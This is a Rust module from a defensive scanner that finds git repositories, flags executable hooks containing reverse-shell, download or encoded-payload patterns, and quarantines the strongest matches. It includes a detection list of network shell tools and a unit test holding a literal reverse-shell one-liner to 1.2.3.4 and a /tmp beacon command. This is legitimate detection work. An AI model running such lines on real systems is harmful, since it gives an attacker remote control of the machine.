//! Detect malicious git hooks that execute code on common git operations.
//!
//! Git hooks are shell scripts (or binaries) that run automatically when the
//! developer executes common commands like `git commit`, `git push`, or
//! `git merge`.  Attackers plant hooks to establish persistence or exfiltrate
//! data every time any developer touches the repository.
//!
//! This module walks common repository root directories up to depth 4, locates
//! every hook file that is executable, and flags suspicious content or binary
//! hooks.

use std::os::unix::fs::PermissionsExt;
use std::path::{Path, PathBuf};

use crate::core::{DefenderContext, Finding, Result, Severity, Verdict};

/// Well-known hook names defined by git.
const HOOK_NAMES: &[&str] = &[
    "applypatch-msg",
    "pre-applypatch",
    "post-applypatch",
    "pre-commit",
    "pre-merge-commit",
    "prepare-commit-msg",
    "commit-msg",
    "post-commit",
    "pre-rebase",
    "post-checkout",
    "post-merge",
    "pre-push",
    "pre-receive",
    "update",
    "proc-receive",
    "post-receive",
    "post-update",
    "reference-transaction",
    "push-to-checkout",
    "pre-auto-gc",
    "post-rewrite",
    "sendemail-validate",
    "fsmonitor-watchman",
    "post-index-change",
];

/// Top-level directories to search for git repositories.
const SEARCH_ROOTS: &[&str] = &["/root", "/var/www", "/opt", "/srv"];

/// Substrings in hook content that are always suspicious.
const SUSPICIOUS_STRINGS: &[(&str, Severity)] = &[
    ("/dev/tcp/", Severity::Critical), // reverse shell
    ("mkfifo", Severity::Critical),    // named pipe — common in reverse shells
    ("bash -i", Severity::Critical),   // interactive bash (reverse shell)
    ("sh -c", Severity::High),         // arbitrary command execution
    ("exec", Severity::High),          // exec replaces the process
    ("eval", Severity::High),          // eval executes a string
    ("/tmp/", Severity::Critical),     // staging in /tmp
    ("/dev/shm/", Severity::Critical), // staging in shared memory
    ("curl", Severity::High),          // network download
    ("wget", Severity::High),          // network download
    ("nc ", Severity::High),           // netcat (note trailing space to avoid matching "include")
    ("ncat", Severity::High),          // ncat
    ("base64", Severity::High),        // encoded payload
    ("python -c", Severity::High),     // Python one-liner
    ("perl -e", Severity::High),       // Perl one-liner
];

// ── Repository discovery ──────────────────────────────────────────────────────

/// Whether `dir` is a git repository (has a `.git/` subdirectory).
fn is_git_repo(dir: &Path) -> bool {
    dir.join(".git").is_dir()
}

/// Whether `dir` looks like a bare git repository
/// (contains `hooks/` and `config` directly, but no working tree).
fn is_bare_repo(dir: &Path) -> bool {
    dir.join("hooks").is_dir() && dir.join("config").is_file()
}

/// Collect home directories from `/etc/passwd`.
fn home_dirs_from_passwd() -> Vec<PathBuf> {
    let Ok(content) = std::fs::read_to_string("/etc/passwd") else {
        return Vec::new();
    };
    content
        .lines()
        .filter_map(|line| {
            let parts: Vec<&str> = line.splitn(7, ':').collect();
            if parts.len() >= 6 {
                let home = PathBuf::from(parts[5]);
                if home.is_dir() { Some(home) } else { None }
            } else {
                None
            }
        })
        .collect()
}

/// Walk `root` up to `max_depth` looking for git repositories.
/// Returns pairs of (repo_root, hooks_directory).
fn find_repos(root: &Path, max_depth: u32) -> Vec<(PathBuf, PathBuf)> {
    let mut found = Vec::new();
    if max_depth == 0 {
        return found;
    }

    if is_git_repo(root) {
        found.push((root.to_path_buf(), root.join(".git").join("hooks")));
        return found; // don't descend into a repo's own subtree
    }
    if is_bare_repo(root) {
        found.push((root.to_path_buf(), root.join("hooks")));
        return found;
    }

    let Ok(entries) = std::fs::read_dir(root) else {
        return found;
    };
    for entry in entries.flatten() {
        let path = entry.path();
        if path.is_dir() && !path.is_symlink() {
            found.extend(find_repos(&path, max_depth - 1));
        }
    }
    found
}

/// Every hook git may run for a repo: any non-`.sample` file in the hooks
/// directory (git runs about twenty names, not just the common ones) plus
/// the directory named by `core.hooksPath` in the repo config, which moves
/// hooks somewhere nobody looks.
fn hook_files(repo: &Path, hooks_dir: &Path) -> Vec<PathBuf> {
    let mut dirs = vec![hooks_dir.to_path_buf()];
    let config = if repo.join(".git").is_dir() {
        repo.join(".git").join("config")
    } else {
        repo.join("config")
    };
    if let Some(text) = crate::core::scan::read_text_lossy(&config) {
        for line in text.lines() {
            let t = line.trim();
            if let Some((k, v)) = t.split_once('=')
                && k.trim().eq_ignore_ascii_case("hookspath")
            {
                let v = v.trim().trim_matches('"');
                let p = if Path::new(v).is_absolute() {
                    PathBuf::from(v)
                } else {
                    repo.join(v)
                };
                dirs.push(p);
            }
        }
    }
    let mut out = Vec::new();
    for d in dirs {
        let Ok(entries) = std::fs::read_dir(&d) else {
            continue;
        };
        for e in entries.flatten() {
            let name = e.file_name().to_string_lossy().into_owned();
            if name.ends_with(".sample") || !e.path().is_file() {
                continue;
            }
            // Known names or anything executable (git ignores the rest).
            if HOOK_NAMES.contains(&name.as_str()) || is_executable(&e.path()) {
                out.push(e.path());
            }
        }
    }
    out
}

/// True when any execute bit is set.
fn is_executable(p: &Path) -> bool {
    p.metadata()
        .map(|m| m.permissions().mode() & 0o111 != 0)
        .unwrap_or(false)
}

// ── Hook analysis ─────────────────────────────────────────────────────────────

/// Classification of a hook file.
/// Result of inspecting a git hook file.
#[derive(Debug)]
enum HookVerdict {
    /// Hook looks benign.
    Clean,
    /// Hook matched a suspicious pattern.
    Suspicious {
        /// Severity of the most serious pattern matched.
        severity: Severity,
        /// Human-readable description of what was found.
        reason: String,
    },
}

/// Inspect the content of a hook file and return the worst issue found, if any.
fn analyse_hook(content: &[u8], path: &Path) -> HookVerdict {
    // A non-shell-script executable (no `#!` shebang) is highly suspicious —
    // ELF binaries in a hooks directory are almost never legitimate.
    let starts_with_shebang = content.starts_with(b"#!");
    if !starts_with_shebang {
        return HookVerdict::Suspicious {
            severity: Severity::Critical,
            reason: format!(
                "hook {} has no shebang — likely an ELF binary planted as a hook",
                path.display()
            ),
        };
    }

    // Scan text content for suspicious substrings.
    let text = String::from_utf8_lossy(content);
    let mut worst_severity: Option<Severity> = None;
    let mut worst_reason = String::new();

    for (pattern, sev) in SUSPICIOUS_STRINGS {
        if text.contains(pattern) {
            let is_worse = worst_severity.is_none_or(|prev: Severity| *sev < prev); // Critical < High < Medium < Info
            if is_worse {
                worst_severity = Some(*sev);
                worst_reason = format!(
                    "hook {} contains suspicious pattern {:?}",
                    path.display(),
                    pattern
                );
            }
        }
    }

    if let Some(severity) = worst_severity {
        HookVerdict::Suspicious {
            severity,
            reason: worst_reason,
        }
    } else {
        HookVerdict::Clean
    }
}

/// Whether a hook carries strong enough evidence to quarantine automatically:
/// a binary hook (no shebang), a strong shared pattern, or a command run from
/// a volatile directory.
fn hook_is_removable(content: &[u8]) -> bool {
    if !content.starts_with(b"#!") {
        return true;
    }
    let text = String::from_utf8_lossy(content);
    text.lines().any(|line| {
        crate::core::scan::has_strong_reason(&crate::core::scan::suspicious_matches(line))
            || crate::core::scan::executes_from_volatile_dir(line, &|_| false)
    })
}

// ── Entry point ───────────────────────────────────────────────────────────────

/// Scan all git repositories for malicious hooks.
pub fn run(ctx: &DefenderContext) -> Result {
    // Build the list of root directories to search.
    let mut search_roots: Vec<PathBuf> = home_dirs_from_passwd();
    for root in SEARCH_ROOTS {
        let p = PathBuf::from(root);
        if p.is_dir() {
            search_roots.push(p);
        }
    }

    // De-duplicate (e.g. /root might be in both passwd and SEARCH_ROOTS).
    search_roots.sort();
    search_roots.dedup();

    for root in &search_roots {
        for (_repo, hooks_dir) in find_repos(root, 4) {
            for hook_path in hook_files(&_repo, &hooks_dir) {
                // Only flag executable hooks (sample files shipped by git are
                // non-executable on purpose).
                let Ok(meta) = hook_path.metadata() else {
                    continue;
                };
                if meta.permissions().mode() & 0o111 == 0 {
                    continue;
                }

                let content = match std::fs::read(&hook_path) {
                    Ok(b) => b,
                    Err(e) => {
                        ctx.log_msg(&format!(
                            "[-] git_hooks: could not read {}: {}",
                            hook_path.display(),
                            e
                        ));
                        continue;
                    }
                };

                match analyse_hook(&content, &hook_path) {
                    HookVerdict::Clean => {}
                    HookVerdict::Suspicious { severity, reason } => {
                        ctx.log_evidence_file(&hook_path);

                        // Same policy as every other remediating module: only
                        // strong evidence removes anything. `exec`, `curl` or
                        // `base64` alone are routine in pre-commit / husky hooks.
                        let should_remove = hook_is_removable(&content);
                        let removed = should_remove && ctx.remove_path_logged(&hook_path);

                        ctx.emit(
                            Finding::new(severity, "git_hooks", reason.clone(), reason)
                                .with_path(hook_path.clone())
                                .with_context("removed", removed.to_string())
                                .with_verdict(
                                    if should_remove {
                                        Verdict::Remove
                                    } else {
                                        Verdict::Investigate
                                    },
                                    if removed {
                                        "Hook moved to quarantine: it matched a strong indicator \
                                         (reverse shell, pipe-to-shell, execution from /tmp)."
                                    } else if should_remove {
                                        "Hook matched a strong indicator but could not be \
                                         quarantined — remove it by hand."
                                    } else {
                                        "Only weak patterns matched, which legitimate hooks use \
                                         too. Review the hook and remove it if unexpected."
                                    },
                                ),
                        );
                    }
                }
            }
        }
    }

    Ok(())
}

#[cfg(test)]
mod removal_policy_tests {
    use super::hook_is_removable;

    #[test]
    fn routine_hook_helpers_are_not_quarantined() {
        let precommit = b"#!/usr/bin/env bash\nexec pre-commit run --hook-stage commit \"$@\"\n";
        assert!(!hook_is_removable(precommit));
        let husky = b"#!/bin/sh\n. \"$(dirname \"$0\")/_/husky.sh\"\nnpx lint-staged\n";
        assert!(!hook_is_removable(husky));
        assert!(hook_is_removable(
            b"#!/bin/sh\nbash -i >& /dev/tcp/1.2.3.4/9 0>&1\n"
        ));
        assert!(hook_is_removable(b"#!/bin/sh\n/tmp/.x/beacon &\n"));
    }
}
